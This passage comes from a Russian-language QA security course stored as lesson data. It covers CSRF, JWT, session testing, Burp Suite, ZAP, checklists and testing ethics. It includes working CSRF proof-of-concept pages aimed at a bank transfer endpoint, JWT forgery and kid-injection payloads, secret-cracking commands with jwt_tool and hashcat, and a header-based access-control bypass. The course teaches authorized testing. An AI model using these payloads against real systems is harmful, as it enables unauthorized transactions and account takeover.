                  code: 'def test_session_fixation_and_logout(http):\n    anon = http.get(f\'{BASE}/api/csrf\').cookies.get(\'sid\')\n    http.post(f\'{BASE}/api/login\', json={\'email\': \'a@x.com\', \'password\': \'secret\'})\n    authed = http.cookies.get(\'sid\')\n    assert authed and authed != anon, \'SID не ротировался при логине\'\n\n    http.post(f\'{BASE}/api/logout\')\n    r = http.get(f\'{BASE}/api/me\', headers={\'Cookie\': f\'sid={authed}\'})\n    assert r.status_code == 401, \'сессия жива после логаута\'',
                },
              ],
            },
            {
              id: 'qa-l45-s2',
              title: 'CSRF: атака через чужой сайт',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'CSRF (Cross-Site Request Forgery) — злоумышленник заставляет браузер жертвы отправить запрос от её имени. Жертва залогинена, куки отправляются автоматически, и действие выполняется без её ведома.',
                },
                {
                  type: 'mermaid',
                  caption: 'Как работает CSRF-атака',
                  code: `sequenceDiagram
                    participant V as Жертва
                    participant E as evil.com
                    participant B as bank.com

                    Note over V,B: Жертва залогинена,<br/>в браузере cookie bank.com
                    V->>E: Открывает evil.com
                    E-->>V: HTML со скрытым img/form
                    Note over V: Браузер автоматически<br/>отправляет запрос на bank.com<br/>с cookie
                    V->>B: POST /transfer (to=evil, amount=10000)<br/>Cookie: session=...
                    B-->>V: 200 OK — перевод выполнен
                    Note over B: Без CSRF-токена сервер<br/>не отличит запрос жертвы<br/>от запроса злоумышленника`,
                },
                {
                  type: 'code',
                  lang: 'html',
                  caption: 'Как выглядит CSRF-атака',
                  code: '<!-- Страница злоумышленника evil.com -->\n<h1>Выиграйте iPhone!</h1>\n<img src="https://bank.com/transfer?to=evil&amount=10000"\n     style="display:none">\n\n<!-- Жертва заходит на evil.com, картинка «загружается»,\n     браузер шлёт GET с куками bank.com → перевод выполняется -->\n\n<!-- Или через POST: -->\n<form action="https://bank.com/transfer" method="POST" id="f">\n  <input name="to" value="evil">\n  <input name="amount" value="10000">\n</form>\n<script>document.getElementById("f").submit()</script>',
                },
                {
                  type: 'list',
                  items: [
                    'CSRF-токен: уникальный токен в форме/заголовке, проверяется на сервере',
                    'SameSite cookie: браузер не отправит куки при cross-site запросе (Lax или Strict)',
                    'Проверка Origin / Referer: сервер отвергает запросы с чужого origin',
                    'GET-запросы не должны менять состояние (только POST/PUT/DELETE с CSRF-токеном)',
                    'Проверять: удаётся ли выполнить действие с чужого домена без CSRF-токена',
                  ],
                },
                {
                  type: 'note',
                  text: 'CSRF-защита не нужна для stateless API с Bearer-токеном в заголовке (не в куках) — токен не отправляется автоматически. Но если приложение использует cookies для аутентификации — CSRF обязателен.',
                },
                {
                  type: 'p',
                  text: 'CSRF-токен защищает, только если он непредсказуем, привязан к сессии, проверяется на сервере и не передаётся в URL. Типичные дефекты: токен валиден для любой сессии (double-submit cookie без подписи и без привязки), проверка выполняется только при наличии заголовка X-CSRF-Token (уберите заголовок — проверка пропускается), токен не ротируется после логина, состояние меняется по GET, а эндпоинт принимает JSON с Content-Type: text/plain — такую форму браузер отправит cross-site без preflight.',
                },
                {
                  type: 'code',
                  caption: 'Обход CSRF-защиты, которую проверяют неправильно',
                  lang: 'text',
                  code: '<!-- JSON-эндпоинт без проверки Content-Type: браузер отправит text/plain -->\n<form action=\'https://bank.example/transfer\' method=\'POST\' enctype=\'text/plain\'>\n  <input name=\'{"to":"attacker","amount":1000,"x":"\' value=\'"}\'>\n</form>\n<script>document.forms[0].submit()</script>\n\n<!-- Состояние меняется по GET: ни токена, ни формы не нужно -->\n<img src=\'https://bank.example/transfer?to=attacker&amount=1000\'>\n\n<!-- Проверка токена только при наличии заголовка: -->\n<!-- уберите X-CSRF-Token и повторите POST -->',
                },
                {
                  type: 'table',
                  caption: 'Режимы SameSite',
                  head: ['Режим', 'Когда cookie отправляется', 'Что важно для теста'],
                  rows: [
                    ['Strict', 'только same-site запросы', 'ломает возврат по ссылке из письма; проверяйте UX'],
                    ['Lax', 'same-site + top-level GET-навигация', 'не защищает GET-действия; проверяйте, что GET не меняет состояние'],
                    ['None', 'всегда, обязателен Secure', 'нужен для кросс-доменных сценариев; проверяйте, что это осознанно'],
                  ],
                },
                {
                  type: 'note',
                  text: 'API с Bearer-токеном в заголовке CSRF не подвержен: браузер не подставляет токен автоматически. Но если тот же API принимает cookie — защита нужна. Отдельно проверяйте login CSRF (жертву логинят в аккаунт атакующего) и CORS с Access-Control-Allow-Credentials: true: сам по себе он не CSRF, но в связке с доверенным Origin даёт чтение ответов.',
                },
              ],
            },
            {
              id: 'qa-l45-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что считается правильной защитой от CSRF?',
                options: [
                  { id: 'a', text: 'CSRF-токен в форме или заголовке, проверяемый на сервере' },
                  { id: 'b', text: 'Cookie с флагом SameSite=Strict или SameSite=Lax' },
                  { id: 'c', text: 'Запрет JavaScript на сайте' },
                  { id: 'd', text: 'Проверка заголовка Origin или Referer' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'CSRF-токен, SameSite cookies и проверка Origin — три стандартные защиты. Запрет JS сломает приложение и не защитит от form-based CSRF (форму можно отправить без JS).',
              },
            },
            {
              id: 'qa-l45-s4',
              title: 'JWT: три атаки, которые надо проверить',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Большинство современных API используют JWT для аутентификации. JWT — это не «безопасная сессия по умолчанию». Три классические атаки, которые ловят даже на собеседовании middle QA.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Атака 1: algorithm=none',
                  code: 'Заголовок JWT: {"alg": "none", "typ": "JWT"}\nPayload: {"sub": "admin", "role": "admin"}\nПодпись: (пустая)\n\nНекоторые библиотеки принимают такой токен как валидный —\nпроверка подписи «отключена» заголовком.\n\nПроверка: меняем alg на "none" и убираем подпись. API примет? — дыра.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Атака 2: подмена данных в payload',
                  code: 'Оригинальный: {"sub": "user1", "role": "user"}   + подпись\nИзменённый:  {"sub": "user1", "role": "admin"}  + подпись?\n\nЕсли API не проверяет подпись (или использует слабый секрет) —\nпринимает изменённый токен. Проверка: заменить role, попробовать\nснова с той же подписью. Приняло? — дыра.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Атака 3: слабый секрет (brute-force)',
                  code: 'JWT подписывается секретом. Если секрет "secret" или "123456" —\nего можно подобрать за секунды через hashcat или jwt-cracker.\n\nПроверка:\n  jwt_tool <token> -C -d wordlist.txt\n  # если подобрался — скомпрометирован, любой может подписывать токены',
                },
                {
                  type: 'list',
                  items: [
                    'algorithm=none — старые уязвимости, но всё ещё встречаются',
                    'Подмена role/sub в payload — проверяет, что API действительно валидирует подпись',
                    'Слабый секрет — подбирается hashcat / jwt_tool за минуты',
                    'Срок жизни токена: если access живёт сутками — при утечке катастрофа',
                    'Refresh-токен должен быть одноразовым или ротироваться',
                  ],
                },
                {
                  type: 'note',
                  text: 'Инструмент jwt_tool (Python) делает все три атаки автоматически. Но понимание, что именно ломается, важнее — иначе не объяснить разработчику, как чинить. На собеседовании senior QA: «как проверить JWT на безопасность?» — три пункта выше.',
                },
                {
                  type: 'p',
                  text: 'Три классические атаки — alg=none, подмена payload и слабый секрет — не исчерпывают JWT. Более редкие, но реальные: путаница алгоритмов RS256 → HS256, когда сервер проверяет HMAC-подпись публичным ключом, который атакующий знает; инъекция в kid, если заголовок попадает в путь к файлу или SQL-запрос; подмена jku/x5u на свой JWKS-эндпоинт; отсутствие проверки exp/aud/iss; отсутствие отзыва токена после логаута и смены пароля.',
                },
                {
                  type: 'table',
                  caption: 'Атаки на JWT и их признак',
                  head: ['Атака', 'Что отправляем', 'Признак уязвимости'],
                  rows: [
                    ['alg=none', 'заголовок {"alg":"none"}, подпись пустая', '200 на защищённом эндпоинте'],
                    ['RS256 → HS256', 'подпись HMAC публичным ключом', '200, токен принят'],
                    ['kid injection', '../../dev/null, \' OR 1=1--', '200 или 500 с трейсом'],
                    ['jku / x5u', 'ссылка на свой JWKS', '200, ключ атакующего принят'],
                    ['Просроченный exp', 'exp в прошлом', '200 вместо 401'],
                    ['Чужой aud', 'aud другого сервиса', '200 вместо 401'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'jwt_tool и hashcat: три быстрые проверки',
                  lang: 'bash',
                  code: 'python3 jwt_tool.py "$TOKEN" -X a                 # alg:none\npython3 jwt_tool.py "$TOKEN" -X b                 # RS256 -> HS256, ключ по запросу\npython3 jwt_tool.py "$TOKEN" -C -d rockyou.txt     # подбор HS256-секрета\nhashcat -m 16500 jwt.txt rockyou.txt               # то же офлайн',
                },
                {
                  type: 'note',
                  text: 'Проверять нужно не только подпись, но и claims: exp с малым запасом, aud и iss строго равны ожидаемым, jti отзывается при логауте. Секрет короче 32 байт для HS256 подбирается офлайн за минуты. Access-токен — короткоживущий, refresh — httpOnly cookie с ротацией; хранение токена в localStorage превращает любую XSS в угон сессии.',
                },
              ],
            },
            {
              id: 'qa-l45-s5',
              title: 'Проверь себя: JWT и сессии',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте атаку на JWT и её суть',
                pairs: [
                  { left: 'algorithm=none', right: 'Подпись отключена заголовком токена' },
                  { left: 'Подмена payload', right: 'Изменение role/sub без пересчёта подписи' },
                  { left: 'Слабый секрет', right: 'Секрет подбирается hashcat за минуты' },
                  { left: 'Долгий срок жизни', right: 'Утекший access-токен работает сутками' },
                ],
                explanation:
                  'none — отключённая подпись. Подмена payload — проверка, что API реально валидирует. Слабый секрет — brute-force. Долгий срок — риск утечки. Четыре классические проблемы JWT, которые проверяет QA.',
              },
            },
          ],
        },
        {
          id: 'qa-l46',
          title: 'Инструменты: Burp Suite и OWASP ZAP',
          minutes: 25,
          steps: [
            {
              id: 'qa-l46-s1',
              title: 'Burp Suite Community',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Burp Suite — стандарт индустрии для ручного тестирования веб-безопасности. Community Edition бесплатен, но с ограничениями (нет автоматического сканера, throttled Intruder). Для обучения и ручных проверок — более чем достаточно.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Основные модули Burp',
                  code: 'Proxy       — перехват и модификация всех запросов (главный модуль)\nRepeater    — «отправить запрос ещё раз с изменениями»\nIntruder    — автоматизация перебора (fuzzing, brute force)\nDecoder     — base64, url-encode, hex\nComparer    — сравнение двух ответов (найти разницу)\nScanner     — в Pro: автоматический поиск уязвимостей',
                },
                {
                  type: 'list',
                  items: [
                    'Скачать: portswigger.net/burp/communitydownload (бесплатно)',
                    'Настроить браузер: прокси 127.0.0.1:8080, установить CA-сертификат Burp',
                    'Или использовать встроенный браузер Burp (проще)',
                    'Repeater — 80% работы: взять запрос из Proxy, изменить, отправить, посмотреть ответ',
                    'Intruder — для перебора id, токенов, паролей (в Community медленный — это ограничение)',
                  ],
                },
                {
                  type: 'note',
                  text: 'На собеседовании по безопасности почти гарантированно спросят: «Каким инструментом работали?». Burp — самый частый ответ. Если не работали — установите и потратьте вечер на Repeater. Это базовый навык.',
                },
                {
                  type: 'p',
                  text: 'Первое, что настраивается в Burp, — scope, а не перехват. В Target → Scope добавьте только те хосты, на которые у вас есть разрешение, и включите Filter by scope в Proxy, Repeater и History: иначе в историю попадут сторонние домены, а вместе с ними — чужие токены и персональные данные. Платёжные провайдеры, OAuth-провайдеры, аналитика и CDN почти всегда вне scope: их тестирование без отдельного разрешения — нарушение. Если трафик идёт через корпоративный прокси, настройте upstream proxy; для клиентов со строгой проверкой TLS установите CA-сертификат Burp в браузер или на устройство.',
                },
                {
                  type: 'table',
                  caption: 'Модули Burp и ограничения Community',
                  head: ['Модуль', 'Задача', 'Ограничение Community'],
                  rows: [
                    ['Proxy', 'перехват, история, фильтры, match and replace', 'нет'],
                    ['Repeater', 'повтор запроса с правками, сравнение ответов', 'нет'],
                    ['Intruder', 'перебор id, токенов, логинов', 'сильно замедлен'],
                    ['Decoder / Comparer', 'кодирование, поиск различий в ответах', 'нет'],
                    ['Scanner', 'автоматический поиск уязвимостей', 'только в Pro'],
                    ['Collaborator', 'внешние взаимодействия (SSRF, blind XSS)', 'только в Pro'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Тот же запрос из Repeater — через curl и прокси',
                  lang: 'bash',
                  code: 'curl -x http://127.0.0.1:8080 -k -i \'https://staging.example.com/api/orders/123\' -H \'Authorization: Bearer TOKEN_A\'\n\n# сохранить запрос из истории Burp в файл и воспроизвести,\n# чтобы приложить к баг-репорту воспроизводимую команду:\ncurl -s -o /dev/null -w \'%{http_code} %{size_download}\\n\' -x http://127.0.0.1:8080 -k \'https://staging.example.com/api/orders/124\' -H \'Authorization: Bearer TOKEN_A\'',
                },
                {
                  type: 'note',
                  text: 'Scope — это не только удобство, но и юридическая граница. Всё, что вы отправили за пределы согласованных хостов, вы отправили без разрешения. Перед сессией сохраните проект Burp, зафиксируйте список хостов и время теста: при разборе инцидента это единственное доказательство, что вы не вышли за рамки.',
                },
              ],
            },
            {
              id: 'qa-l46-s2',
              title: 'OWASP ZAP и автоматизация',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'OWASP ZAP — бесплатный аналог Burp с упором на автоматизацию. Сканирует сайт, находит типовые уязвимости (XSS, SQLi, open redirect, missing headers). Не заменит ручную проверку, но хорош как «первый проход».',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Быстрый старт ZAP (CLI)',
                  code: '# Полное сканирование сайта (5–30 минут в зависимости от размера)\ndocker run -t ghcr.io/zaproxy/zaproxy:stable \\\n  zap-full-scan.py -t https://staging.example.com \\\n  -r report.html\n\n# Baseline: быстрая проверка (1–2 минуты), только пассивные проверки\ndocker run -t ghcr.io/zaproxy/zaproxy:stable \\\n  zap-baseline.py -t https://staging.example.com',
                },
                {
                  type: 'list',
                  items: [
                    'Baseline scan — можно ставить в CI: пассивные проверки, не ломает приложение',
                    'Full scan — на staging перед релизом: активные проверки, может менять данные',
                    'НЕ запускать full scan на проде — реально может что-то сломать',
                    'Отчёт в HTML/JSON — артефакт для разработчика',
                  ],
                },
                {
                  type: 'note',
                  text: 'ZAP и Burp — дополняют друг друга: ZAP — быстрый автоматический проход, Burp — глубокая ручная проверка. На собеседовании упоминание обоих показывает, что вы понимаете разницу между сканером и ручным анализом.',
                },
                {
                  type: 'p',
                  text: 'ZAP сканирует в двух режимах. Passive — анализирует уже прошедший трафик и не отправляет атакующих запросов: безопасно для любого окружения, поэтому baseline-скан ставят на каждый PR. Active — сам отправляет полезные нагрузки (XSS, SQLi, path traversal), может менять и удалять данные: только staging и только с согласованием. Перед активным сканом настройте context: URL, аутентификацию (form-based, script или Bearer), пользователей и политику сканирования; исключите логаут, удаление аккаунта, платёжные операции. Для REST API с OpenAPI используйте API scan: он строит запросы по спецификации и покрывает эндпоинты, до которых краулер не дойдёт.',
                },
                {
                  type: 'table',
                  caption: 'ZAP и Burp: что выбрать',
                  head: ['Критерий', 'OWASP ZAP', 'Burp Suite'],
                  rows: [
                    ['Сканер в бесплатной версии', 'есть', 'только Pro'],
                    ['Ручная работа', 'базовая', 'сильная: Repeater, Comparer, Intruder'],
                    ['Автоматизация и CI', 'родная: CLI, Docker, API', 'через extensions и CI-обвязку'],
                    ['Аутентификация', 'contexts, скрипты', 'session handling rules, macros'],
                    ['Расширения', 'marketplace, scripts', 'BApp Store, Java/Python'],
                    ['Типичное применение', 'быстрый автоматический проход', 'глубокая ручная проверка'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'ZAP в CI: baseline на PR, full — ночью на staging',
                  lang: 'bash',
                  code: 'docker run --rm -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t https://staging.example.com -m 3 -J zap.json -r zap.html -I\n\ndocker run --rm -t ghcr.io/zaproxy/zaproxy:stable zap-full-scan.py -t https://staging.example.com -m 30 -r full.html\n\n# отчёты — артефакт пайплайна: zap.json парсится в Allure или в quality gate',
                },
                {
                  type: 'note',
                  text: 'Сканер не «находит уязвимости», а генерирует гипотезы. Каждый alert проверяется вручную: воспроизведите запрос в Repeater, посмотрите evidence, убедитесь, что параметр действительно влияет на ответ. Ложное срабатывание помечается в ZAP с причиной, а не отключается глобально. Если правило выключено для всего проекта, через месяц никто не вспомнит почему.',
                },
              ],
            },
            {
              id: 'qa-l46-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какой модуль Burp используют чаще всего для ручной проверки уязвимостей?',
                options: [
                  { id: 'a', text: 'Scanner' },
                  { id: 'b', text: 'Repeater' },
                  { id: 'c', text: 'Decoder' },
                  { id: 'd', text: 'Comparer' },
                ],
                correct: ['b'],
                explanation:
                  'Repeater — «отправить запрос ещё раз с изменениями». С его помощью проверяют IDOR, SQLi, XSS вручную: меняют id, вставляют нагрузки, смотрят ответ. Scanner только в Pro, Decoder и Comparer — вспомогательные.',
              },
            },
            {
              id: 'qa-l46-s4',
              title: 'Практический workflow с Repeater',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Repeater — главный инструмент ручной проверки. Разберём типичный workflow на примере проверки IDOR в API заказов.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Пошаговый workflow',
                  code: '1. Proxy: включить перехват (Intercept is on)\n2. В браузере открыть /orders — Burp ловит GET /api/orders/123\n3. Правый клик → Send to Repeater (Ctrl+R)\n4. В Repeater: изменить id 123 → 124 → Send\n5. Смотрим ответ:\n     - 200 + чужой заказ → IDOR\n     - 403 → защита работает\n     - 404 → тоже приемлемо\n6. Если 200 — сохранить запрос (Save item) → приложить к баг-репорту',
                },
                {
                  type: 'list',
                  items: [
                    'Перехват запроса — Proxy с включённым Intercept',
                    'Send to Repeater — Ctrl+R (или правый клик)',
                    'В Repeater — изменить параметр и Send, смотреть ответ',
                    'История запросов в Repeater сохраняется — удобно возвращаться',
                    'Не забывать выключать Intercept после — иначе все запросы «висят»',
                  ],
                },
                {
                  type: 'note',
                  text: 'Не «жмите всё подряд» в Burp — меняйте по одному параметру. Если изменить id и роль одновременно, потом не понять, что именно сработало. На собеседовании middle QA: «как проверить IDOR через Burp?» — это workflow.',
                },
                {
                  type: 'p',
                  text: 'Работа в Repeater — это эксперимент с одной переменной. Сохраните исходный запрос, меняйте ровно один параметр за отправку и сравнивайте три вещи: статус, длину тела и сам ответ. Если меняете id и роль одновременно, потом невозможно сказать, что именно сработало. Для сравнения двух ответов отправьте их в Comparer: он подсветит различия в заголовках и теле. Отдельно проверяйте заголовки, которые прокси добавляет или принимает: X-Forwarded-For, X-Original-URL, X-Rewrite-URL, Content-Type и метод.',
                },
                {
                  type: 'table',
                  caption: 'Что менять в запросе и что это проверяет',
                  head: ['Что меняем', 'Зачем', 'Признак проблемы'],
                  rows: [
                    ['id объекта', 'IDOR / BOLA', '200 с чужими данными'],
                    ['Токен: нет / чужой / просроченный', 'аутентификация и авторизация', '200 вместо 401/403'],
                    ['Роль или claims в теле', 'вертикальная эскалация', 'действие выполнено'],
                    ['Content-Type: json → form/text', 'обход парсеров и валидации', 'тело принято и обработано'],
                    ['Метод GET → POST/PUT/DELETE', 'проверка авторизации по методам', 'метод без проверки прав'],
                    ['X-Original-URL, X-Rewrite-URL', 'обход маршрутизации и WAF', 'доступ к /admin через заголовок'],
                    ['Путь: //, %2e, ;, завершающая точка', 'нормализация пути', 'обход правила или 200 на скрытом эндпоинте'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Три запроса, которые отвечают на главный вопрос',
                  lang: 'bash',
                  code: 'BASE=\'https://staging.example.com/api/orders/123\'\n\ncurl -s -o /dev/null -w \'own: %{http_code}\\n\' "$BASE" -H \'Authorization: Bearer TOKEN_A\'\ncurl -s -o /dev/null -w \'foreign: %{http_code}\\n\' "$BASE" -H \'Authorization: Bearer TOKEN_B\'\ncurl -s -o /dev/null -w \'noauth: %{http_code}\\n\' "$BASE"\n\ncurl -s -o /dev/null -w \'bypass: %{http_code}\\n\' \'https://staging.example.com/\' -H \'X-Original-URL: /admin/users\' -H \'Authorization: Bearer TOKEN_A\'',
                },
                {
                  type: 'note',
                  text: 'Repeater не заменяет автоматизацию: найденную дыру сразу превращайте в регрессионный тест на requests или Playwright, иначе через два релиза она вернётся. В баг-репорт кладите сырой запрос, ответ, команду curl и скриншот Comparer — разработчик воспроизведёт за минуту, а не за полчаса.',
                },
              ],
            },
            {
              id: 'qa-l46-s5',
              title: 'Проверь себя: инструменты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте модуль Burp и его назначение',
                pairs: [
                  { left: 'Proxy', right: 'Перехват всех запросов браузера' },
                  { left: 'Repeater', right: 'Повторная отправка запроса с изменениями' },
                  { left: 'Intruder', right: 'Автоматический перебор (id, токены, пароли)' },
                  { left: 'Decoder', right: 'base64, url-encode, hex' },
                ],
                explanation:
                  'Proxy — «поймать». Repeater — «повторить с изменением». Intruder — «перебрать». Decoder — «раскодировать». Это четыре самых используемых модуля. Scanner — только Pro.',
              },
            },
          ],
        },
        {
          id: 'qa-l47',
          title: 'Чек-лист и этика тестировщика',
          minutes: 25,
          steps: [
            {
              id: 'qa-l47-s1',
              title: 'Практический чек-лист',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Не надо помнить весь OWASP наизусть — держите чек-лист. Эти 15 проверок покрывают 80% реальных дыр, которые находят тестировщики на старте.',
                },
                {
                  type: 'list',
                  items: [
                    '1. SQLi в полях ввода, особенно в поиске и логине',
                    '2. XSS: комментарии, профили, чат, всё, что видят другие',
                    '3. IDOR: подмена id в URL/API на чужой объект',
                    '4. Вертикальная эскалация: обычный → админский эндпоинт',
                    '5. Скрытые/отладочные эндпоинты (/debug, /admin, /metrics)',
                    '6. Слабые пароли и отсутствие блокировки после N попыток',
                    '7. Раскрытие существования пользователя через сообщения об ошибке',
                    '8. Сброс пароля: предсказуемый токен, не истекает, многоразовый',
                    '9. Cookies без HttpOnly / Secure / SameSite',
                    '10. Отсутствие CSP или слабая CSP',
                    '11. Прямые ссылки на файлы (/uploads/xxx, S3 без подписи)',
                    '12. CORS: Access-Control-Allow-Origin: *',
                    '13. Раскрытие стека в ошибках (Exception + stack trace)',
                    '14. Rate limiting: отсутствует на логине / API / сбросе пароля',
                    '15. Отладочные заголовки (X-Debug, X-Powered-By, Server)',
                  ],
                },
                {
                  type: 'note',
                  text: 'Начинайте с 3–4 самых важных: IDOR, SQLi, XSS, слабая аутентификация. Если приложение свежее и маленькое — этого хватит. Полный OWASP — для крупных проектов с security-ревью.',
                },
                {
                  type: 'p',
                  text: 'Чек-лист работает, когда он привязан к модели угроз и к данным, а не к списку из интернета. Пройдите по потокам данных: где входят пользовательские данные, где хранятся, где выводятся, какие роли к ним имеют доступ. Дальше каждая проверка получает идентификатор, ссылку на OWASP Top 10 и CWE, приоритет и признак автоматизируемости. Такой чек-лист живёт в тест-менеджменте, обновляется после инцидентов и не дублирует сканер: сканер закрывает шаблонные конфигурации, человек — логику доступа и бизнес-контекст.',
                },
                {
                  type: 'table',
                  caption: 'Проверки, которые чаще всего дают результат',
                  head: ['Область', 'Что проверять', 'OWASP 2021', 'Автоматизация'],
                  rows: [
                    ['Доступ', 'IDOR, вертикальная и контекстная эскалация', 'A01', 'частично, по матрице'],
                    ['Аутентификация', 'перебор, enumeration, MFA, сброс пароля', 'A07', 'частично'],
                    ['Сессии', 'флаги cookie, фиксация, логаут, таймауты', 'A07', 'частично'],
                    ['Инъекции', 'SQLi, NoSQLi, шаблоны, XSS-контексты', 'A03', 'частично, сканером'],
                    ['SSRF', 'URL-параметры, вебхуки, импорт по ссылке', 'A10', 'вручную + Collaborator'],
                    ['Загрузка файлов', 'тип, размер, имя, исполнение, антивирус', 'A04/A08', 'вручную'],
                    ['Заголовки и CSP', 'HSTS, CSP, X-Content-Type-Options, CORS', 'A05', 'да, в CI'],
                    ['Зависимости', 'известные CVE в библиотеках', 'A06', 'да, SCA'],
                    ['Ресурсы', 'rate limit, размер тела, пагинация', 'A04', 'да, нагрузочно'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Чек-лист как данные: приоритет, CWE, способ проверки',
                  lang: 'yaml',
                  code: '# security/checklist.yaml\n- id: SEC-AUTHZ-01\n  title: IDOR в чтении заказов\n  owasp: A01\n  cwe: 639\n  severity: high\n  check: two_accounts\n  steps: [создать заказ A, GET /api/orders/{id} с токеном B]\n  expect: 403 или 404\n- id: SEC-SESS-02\n  title: Сессия не инвалидируется при логауте\n  owasp: A07\n  cwe: 613\n  severity: high\n  check: manual\n- id: SEC-CONF-03\n  title: Отсутствует CSP\n  owasp: A05\n  cwe: 693\n  severity: medium\n  check: header',
                },
                {
                  type: 'note',
                  text: 'Не пытайтесь закрыть весь OWASP за один спринт. Начните с четырёх вещей: доступ к чужим объектам, жизненный цикл сессии, инъекции в самых нагруженных полях и утечка данных в ошибках. Эти четыре пункта дают большинство реальных находок в веб-приложениях малого и среднего размера.',
                },
              ],
            },
            {
              id: 'qa-l47-s2',
              title: 'Этика и границы',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Тестирование безопасности — единственная область QA, где можно случайно совершить преступление. Правила простые, но критичные.',
                },
                {
                  type: 'list',
                  items: [
                    '✅ Тестировать только свои системы или системы, на которые есть письменное разрешение',
                    '✅ На staging / dev, а не на проде (если не оговорено отдельно)',
                    '✅ Сообщать о найденных уязвимостях по защищённому каналу, а не публично',
                    '✅ Не выгружать реальные данные пользователей — использовать тестовые аккаунты',
                    '✅ Не наносить ущерб: не DROP TABLE, не удалять данные, не делать DoS без разрешения',
                    '❌ НЕ тестировать сайты без разрешения — это статья УК (неправомерный доступ к информации)',
                    '❌ НЕ публиковать PoC до исправления',
                    '❌ НЕ использовать найденные уязвимости для выгоды',
                  ],
                },
                {
                  type: 'p',
                  text: 'Легальные способы найти «полигон» для практики:',
                },
                {
                  type: 'list',
                  items: [
                    'PortSwigger Web Security Academy — бесплатные интерактивные лаборатории (websecurityacademy.com)',
                    'OWASP Juice Shop — уязвимое приложение для практики',
                    'HackTheBox, TryHackMe — легальные «хакерские» песочницы',
                    'Bug bounty: HackerOne, Bugcrowd — компании сами платят за найденные баги',
                    'DVWA (Damn Vulnerable Web App) — старый, но классический тренажёр',
                  ],
                },
                {
                  type: 'note',
                  text: 'В резюме: «Тестирование безопасности: OWASP Top 10, Burp Suite, ZAP, практика на PortSwigger Academy (X лабораторий пройдено)». Это честно, легально и показывает реальный навык.',
                },
                {
                  type: 'p',
                  text: 'Легальность теста безопасности определяется не намерением, а письменным разрешением. До начала работ фиксируются правила engagement: какие хосты и учётные записи в scope, какие вне, временное окно, допустимые техники (чтение, изменение, нагрузка), работа с персональными данными, контакт для экстренной остановки. Если в процессе вы нашли что-то за пределами scope — остановитесь и сообщите, а не продолжайте «из интереса». Согласие, полученное в чате от коллеги, не заменяет согласование с владельцем системы.',
                },
                {
                  type: 'table',
                  caption: 'Границы: что допустимо и что нет',
                  head: ['Действие', 'Staging с разрешением', 'Прод без разрешения'],
                  rows: [
                    ['Чтение своих тестовых данных', 'да', 'только явно разрешённые проверки'],
                    ['Подмена id на чужой объект', 'да, если есть тестовые аккаунты', 'нет: доступ к ПДн'],
                    ['Изменение или удаление данных', 'только на тестовых данных', 'нет'],
                    ['Нагрузка и DoS-проверки', 'по отдельному согласованию', 'нет'],
                    ['Социальная инженерия', 'по отдельному согласованию', 'нет'],
                    ['Сканирование сторонних сервисов', 'нет, если они вне scope', 'нет'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Минимальный шаблон правил тестирования',
                  lang: 'yaml',
                  code: 'engagement:\n  client: Example LLC\n  authorized_by: security@example.com\n  window: 2025-03-03 .. 2025-03-14\n  scope:\n    hosts: [staging.example.com, api.staging.example.com]\n    accounts: [qa-a@test, qa-b@test, qa-admin@test]\n  out_of_scope:\n    hosts: [pay.example.com, auth.thirdparty.com, cdn.example.com]\n    techniques: [dos, social_engineering]\n  data_rules:\n    pii: do_not_export\n    evidence: encrypted_storage\n  stop_conditions: [service_down, real_user_data_seen]\n  contact: oncall@example.com',
                },
                {
                  type: 'note',
                  text: 'В России неправомерный доступ к компьютерной информации — ст. 272 УК РФ; работа с персональными данными регулируется 152-ФЗ. В ЕС — GDPR, в США — CFAA и законы штатов. Формулировка «я же тестировщик» не защищает: защищает подписанный scope и отсутствие выхода за него. Если сомневаетесь — задайте вопрос письменно и дождитесь ответа.',
                },
              ],
            },
            {
              id: 'qa-l47-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Вы нашли SQL-инъекцию на сайте конкурента. Что делать?',
                options: [
                  { id: 'a', text: 'Использовать для получения данных — это же интересно' },
                  { id: 'b', text: 'Опубликовать в Twitter — пусть все знают' },
                  { id: 'c', text: 'Сообщить владельцам по защищённому каналу, если есть контакт для security' },
                  { id: 'd', text: 'Ничего — это не ваша ответственность' },
                ],
                correct: ['c'],
                explanation:
                  'Правильный шаг — responsible disclosure: сообщить владельцам. Публикация без предупреждения — безответственно (и может быть незаконно). Использование — преступление. Если контакта нет, можно обратиться через security@ или форму bug bounty.',
              },
            },
            {
              id: 'qa-l47-s4',
              title: 'Responsible disclosure: как сообщать об уязвимости',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Нашли уязвимость — не «просто написали в чат». Правильное сообщение помогает владельцу быстро исправить, а вам — не быть обвинённым в шантаже. Три шага: сообщить приватно, дать время на фикс, согласовать публикацию.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Структура отчёта об уязвимости',
